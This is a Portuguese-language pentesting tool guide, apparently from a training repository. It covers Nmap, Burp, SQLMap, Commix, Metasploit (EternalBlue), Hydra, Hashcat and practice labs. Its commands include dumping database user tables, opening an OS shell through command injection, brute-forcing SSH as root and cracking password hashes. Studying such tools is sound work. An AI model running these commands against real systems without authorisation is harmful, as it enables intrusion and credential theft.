# Ferramentas de Teste de Segurança

## 📋 Índice
- [Distribuições Linux](#distribuições-linux)
- [Ferramentas de Reconhecimento](#ferramentas-de-reconhecimento)
- [Scanners de Vulnerabilidades](#scanners-de-vulnerabilidades)
- [Proxies e Interceptação](#proxies-e-interceptação)
- [Exploração](#exploração)
- [Ferramentas Específicas](#ferramentas-específicas)
- [Ambientes de Prática](#ambientes-de-prática)

## Distribuições Linux

### Kali Linux

**Descrição:** Distribuição Debian focada em testes de segurança com centenas de ferramentas pré-instaladas.

**Instalação:**
```bash
# Download
https://www.kali.org/downloads/

# Via VirtualBox
1. Baixar imagem ISO ou OVA
2. Criar VM com 4GB RAM mínimo, 20GB disco
3. Instalar ou importar
```

**Primeiros Passos:**
```bash
# Atualizar sistema
sudo apt update && sudo apt upgrade -y

# Ferramentas essenciais já instaladas:
# - Burp Suite
# - OWASP ZAP
# - Nmap
# - Nikto
# - SQLMap
# - Metasploit
# - John the Ripper
# - Hashcat
```

### Parrot OS

**Descrição:** Alternativa ao Kali, mais leve e com foco em privacidade.

```bash
# Download
https://www.parrotsec.org/download/
```

## Ferramentas de Reconhecimento

### 1. Nmap

**Uso:** Scanner de portas e serviços

**Instalação:**
```bash
# Debian/Ubuntu
sudo apt install nmap

# macOS
brew install nmap
```

**Comandos Essenciais:**
```bash
# Scan básico
nmap 192.168.1.1

# Scan de portas específicas
nmap -p 80,443 192.168.1.1

# Detectar serviços e versões
nmap -sV 192.168.1.1

# Scan completo
nmap -A -T4 192.168.1.1

# Scripts de vulnerabilidade
nmap --script vuln 192.168.1.1

# Scan de rede inteira
nmap 192.168.1.0/24

# Output em arquivo
nmap -oA resultado 192.168.1.1
```

**Exemplos Práticos:**
```bash
# Descobrir hosts ativos
nmap -sn 192.168.1.0/24

# Top 1000 portas
nmap --top-ports 1000 192.168.1.1

# Scan UDP
nmap -sU 192.168.1.1

# Aggressive scan
nmap -A -T4 192.168.1.1

# Detectar WAF
nmap --script http-waf-detect 192.168.1.1
```

### 2. Whois & DNS Tools

```bash
# Whois - informações de domínio
whois exemplo.com

# DNS lookup
nslookup exemplo.com
dig exemplo.com

# Transferência de zona DNS
dig @ns1.exemplo.com exemplo.com AXFR

# Subdomain enumeration
# Usando sublist3r
sublist3r -d exemplo.com

# Usando amass
amass enum -d exemplo.com
```

### 3. Wafw00f

**Uso:** Detectar Web Application Firewalls

```bash
# Instalação
pip install wafw00f

# Uso
wafw00f https://site-alvo.com
```

### 4. TheHarvester

**Uso:** Coletar emails, subdomínios, IPs

```bash
# Já vem no Kali
theHarvester -d exemplo.com -b google
theHarvester -d exemplo.com -b all
```

## Scanners de Vulnerabilidades

### 1. Nikto

**Uso:** Scanner de vulnerabilidades web

**Instalação:**
```bash
sudo apt install nikto
```

**Comandos:**
```bash
# Scan básico
nikto -h http://site-alvo.com

# Com autenticação
nikto -h http://site-alvo.com -id usuario:senha

# Scan SSL
nikto -h https://site-alvo.com -ssl

# Output em arquivo
nikto -h http://site-alvo.com -o resultado.html -Format html

# Scan de plugins específicos
nikto -h http://site-alvo.com -Plugins headers
```

### 2. OWASP ZAP

**Descrição:** Proxy de interceptação e scanner automatizado

**Instalação:**
```bash
# Já vem no Kali
# Ou download:
https://www.zaproxy.org/download/
```

**Uso Básico:**
```
1. Iniciar ZAP
2. Configurar proxy no navegador (localhost:8080)
3. Navegar no site alvo
4. Usar Spider para mapear
5. Usar Active Scan para encontrar vulnerabilidades
```

**Linha de Comando:**
```bash
# Docker
docker pull owasp/zap2docker-stable

# Quick scan
docker run -t owasp/zap2docker-stable zap-baseline.py \
    -t https://site-alvo.com

# Full scan
docker run -t owasp/zap2docker-stable zap-full-scan.py \
    -t https://site-alvo.com
```

### 3. WPScan

**Uso:** Scanner específico para WordPress

**Instalação:**
```bash
# Gem Ruby
gem install wpscan

# Docker
docker pull wpscanteam/wpscan
```

**Comandos:**
```bash
# Scan básico
wpscan --url https://site-wordpress.com

# Enumerar usuários
wpscan --url https://site-wordpress.com --enumerate u

# Enumerar plugins vulneráveis
wpscan --url https://site-wordpress.com --enumerate vp

# Enumerar temas vulneráveis
wpscan --url https://site-wordpress.com --enumerate vt

# Tudo
wpscan --url https://site-wordpress.com --enumerate u,vp,vt

# Com API token (mais detalhes)
wpscan --url https://site-wordpress.com --api-token SEU_TOKEN
```

### 4. Nuclei

**Uso:** Scanner rápido baseado em templates

**Instalação:**
```bash
go install -v github.com/projectdiscovery/nuclei/v2/cmd/nuclei@latest
```

**Comandos:**
```bash
# Scan básico
nuclei -u https://site-alvo.com

# Com severity específica
nuclei -u https://site-alvo.com -severity critical,high

# Lista de URLs
nuclei -list urls.txt

# Tags específicas
nuclei -u https://site-alvo.com -tags sqli,xss

# Com templates customizados
nuclei -u https://site-alvo.com -t custom-templates/
```

## Proxies e Interceptação

### 1. Burp Suite

**Descrição:** A ferramenta mais popular para testes web

**Instalação:**
- Community Edition: Já vem no Kali
- Professional: https://portswigger.net/burp/pro

**Configuração Inicial:**
```
1. Iniciar Burp Suite
2. Proxy > Options
3. Configurar listener (127.0.0.1:8080)
4. Configurar navegador para usar proxy
5. Importar certificado CA do Burp
```

**Módulos Principais:**

**a) Proxy:**
```
- Interceptar requisições HTTP/HTTPS
- Modificar requisições em tempo real
- Ver histórico completo
```

**b) Repeater:**
```
- Enviar requisições manualmente
- Testar payloads
- Modificar parâmetros
```

**c) Intruder:**
```
- Ataques automatizados
- Fuzzing
- Brute force
- Tipos: Sniper, Battering Ram, Pitchfork, Cluster Bomb
```

**d) Scanner (Pro):**
```
- Scan automatizado de vulnerabilidades
- Crawling
- Audit
```

**Exemplo Prático:**
```
1. Configurar proxy
2. Navegar no site alvo
3. Encontrar requisição de interesse no HTTP History
4. Send to Repeater
5. Modificar parâmetros
6. Testar payloads de SQL Injection, XSS, etc.
```

**Extensões Úteis:**
```
- Autorize: Testar autorização
- Logger++: Melhorar logging
- Turbo Intruder: Intruder mais rápido
- ActiveScan++: Checks adicionais
- JWT Editor: Manipular JSON Web Tokens
```

### 2. mitmproxy

**Uso:** Proxy de linha de comando

**Instalação:**
```bash
pip install mitmproxy
```

**Comandos:**
```bash
# Modo interativo
mitmproxy

# Modo web (UI no navegador)
mitmweb

# Modo daemon
mitmdump

# Com scripts Python
mitmdump -s script.py
```

## Exploração

### 1. SQLMap

**Uso:** Exploração automática de SQL Injection

**Instalação:**
```bash
# Já vem no Kali
# Ou via git:
git clone https://github.com/sqlmapproject/sqlmap.git
cd sqlmap
python sqlmap.py
```

**Comandos Básicos:**
```bash
# Teste básico em URL
sqlmap -u "http://site.com/produto?id=1"

# POST data
sqlmap -u "http://site.com/login" --data="user=admin&pass=test"

# Listar bancos de dados
sqlmap -u "http://site.com/produto?id=1" --dbs

# Selecionar banco
sqlmap -u "http://site.com/produto?id=1" -D nome_banco --tables

# Dump de tabela
sqlmap -u "http://site.com/produto?id=1" -D nome_banco -T users --dump

# Com cookies
sqlmap -u "http://site.com/produto?id=1" --cookie="PHPSESSID=abc123"

# Com proxy (Burp)
sqlmap -u "http://site.com/produto?id=1" --proxy="http://127.0.0.1:8080"

# Batch mode (não interativo)
sqlmap -u "http://site.com/produto?id=1" --batch

# Risk e Level
sqlmap -u "http://site.com/produto?id=1" --level=5 --risk=3
```

**Exemplo Completo:**
```bash
# 1. Capturar requisição no Burp
# 2. Salvar em arquivo request.txt
# 3. Usar SQLMap

sqlmap -r request.txt --dbs --batch

# Se encontrar vuln:
sqlmap -r request.txt -D database_name --tables
sqlmap -r request.txt -D database_name -T users --columns
sqlmap -r request.txt -D database_name -T users -C username,password --dump
```

### 2. Commix

**Uso:** Command Injection automatizado

**Instalação:**
```bash
# Já vem no Kali
# Ou via git:
git clone https://github.com/commixproject/commix.git
```

**Comandos:**
```bash
# Teste básico
commix -u "http://site.com/ping.php?ip=127.0.0.1"

# POST
commix -u "http://site.com/exec.php" --data="cmd=ls"

# Com proxy
commix -u "http://site.com/ping.php?ip=127.0.0.1" --proxy="http://127.0.0.1:8080"

# OS shell
commix -u "http://site.com/ping.php?ip=127.0.0.1" --os-shell
```

### 3. XSStrike

**Uso:** Detectar e explorar XSS

**Instalação:**
```bash
git clone https://github.com/s0md3v/XSStrike.git
cd XSStrike
pip install -r requirements.txt
```

**Comandos:**
```bash
# Scan básico
python xsstrike.py -u "http://site.com/search?q=test"

# Crawl e scan
python xsstrike.py -u "http://site.com" --crawl

# Com payload específico
python xsstrike.py -u "http://site.com/search?q=test" --payload="<script>alert(1)</script>"
```

### 4. Metasploit Framework

**Uso:** Framework de exploração completo

**Comandos Básicos:**
```bash
# Iniciar console
msfconsole

# Buscar exploits
search apache

# Usar exploit
use exploit/windows/smb/ms17_010_eternalblue

# Ver opções
show options

# Configurar
set RHOSTS 192.168.1.100
set LHOST 192.168.1.50

# Executar
exploit
```

## Ferramentas Específicas

### 1. Hashcat / John the Ripper

**Uso:** Quebrar hashes de senhas

**Hashcat:**
```bash
# MD5
hashcat -m 0 -a 0 hash.txt wordlist.txt

# SHA256
hashcat -m 1400 -a 0 hash.txt wordlist.txt

# bcrypt
hashcat -m 3200 -a 0 hash.txt wordlist.txt

# Com regras
hashcat -m 0 -a 0 hash.txt wordlist.txt -r rules/best64.rule

# Brute force
hashcat -m 0 -a 3 hash.txt ?l?l?l?l?l?l?l?l
```

**John the Ripper:**
```bash
# Hash automático
john hash.txt

# Wordlist
john --wordlist=wordlist.txt hash.txt

# Com regras
john --wordlist=wordlist.txt --rules hash.txt

# Ver resultados
john --show hash.txt
```

### 2. Hydra

**Uso:** Brute force em serviços

```bash
# HTTP POST
hydra -l admin -P passwords.txt site.com http-post-form \
"/login:username=^USER^&password=^PASS^:Invalid"

# SSH
hydra -l root -P passwords.txt ssh://192.168.1.100

# FTP
hydra -l admin -P passwords.txt ftp://192.168.1.100

# Com lista de usuários e senhas
hydra -L users.txt -P passwords.txt ssh://192.168.1.100
```

### 3. Gobuster / Dirb / Dirsearch

**Gobuster:**
```bash
# Diretórios
gobuster dir -u https://site.com -w wordlist.txt

# Com extensões
gobuster dir -u https://site.com -w wordlist.txt -x php,html,txt

# DNS
gobuster dns -d exemplo.com -w subdomains.txt
```

**Dirsearch:**
```bash
python3 dirsearch.py -u https://site.com

# Com extensões específicas
python3 dirsearch.py -u https://site.com -e php,html,js
```

### 4. Git-dumper

**Uso:** Baixar repositório .git exposto

```bash
# Instalação
pip install git-dumper

# Uso
git-dumper http://site.com/.git/ output/
```

## Ambientes de Prática

### 1. DVWA (Damn Vulnerable Web Application)

```bash
# Docker
docker pull vulnerables/web-dvwa
docker run -d -p 80:80 vulnerables/web-dvwa

# Acessar: http://localhost
# Login: admin / password
```

### 2. WebGoat (OWASP)

```bash
# Docker
docker pull webgoat/goatandwolf
docker run -p 8080:8080 -p 9090:9090 webgoat/goatandwolf

# Acessar: http://localhost:8080/WebGoat
```

### 3. Juice Shop (OWASP)

```bash
# Docker
docker pull bkimminich/juice-shop
docker run -d -p 3000:3000 bkimminich/juice-shop

# Acessar: http://localhost:3000
```

### 4. HackTheBox

```
https://www.hackthebox.com/
- Plataforma online com VMs vulneráveis
- Requer registro gratuito
- Níveis: Easy, Medium, Hard
```

### 5. TryHackMe

```
https://tryhackme.com/
- Plataforma de aprendizado interativo
- Salas temáticas
- Ideal para iniciantes
```

### 6. PortSwigger Academy

```
https://portswigger.net/web-security
- Labs gratuitos
- Cada lab ensina uma vulnerabilidade específica
- Excelente para aprendizado
```

## Wordlists

### Locais Comuns (Kali Linux)

```bash
# SecLists (mais completo)
/usr/share/seclists/

# Wordlists gerais
/usr/share/wordlists/

# Dirbuster
/usr/share/wordlists/dirbuster/

# Senhas comuns
/usr/share/wordlists/rockyou.txt
```

### Download SecLists

```bash
# Git
git clone https://github.com/danielmiessler/SecLists.git

# Ou via apt
sudo apt install seclists
```

## Configuração de Ambiente Completo

### Script de Setup (Debian/Ubuntu)

```bash
#!/bin/bash

# Atualizar sistema
sudo apt update && sudo apt upgrade -y

# Ferramentas essenciais
sudo apt install -y \
    nmap \
    nikto \
    sqlmap \
    hydra \
    gobuster \
    wpscan \
    git \
    python3-pip \
    docker.io

# Instalar Burp Suite Community
wget https://portswigger.net/burp/releases/download -O burpsuite.jar

# SecLists
git clone https://github.com/danielmiessler/SecLists.git ~/SecLists

# Ferramentas Python
pip3 install \
    requests \
    beautifulsoup4 \
    pwntools \
    impacket

echo "Setup concluído!"
```

## 🎯 Resumo

**Ferramentas Essenciais para Iniciantes:**
1. Nmap - Reconhecimento
2. Burp Suite - Interceptação e teste manual
3. OWASP ZAP - Scanner automatizado
4. SQLMap - SQL Injection
5. Nikto - Scanner web
6. Gobuster - Enumeração de diretórios
7. Hydra - Brute force

**Ambientes de Prática:**
1. DVWA - Básico
2. Juice Shop - Moderno
3. WebGoat - Didático
4. PortSwigger Labs - Específico por vulnerabilidade
5. HackTheBox - Avançado

---

**Voltar para:** [README Principal](../README.md)

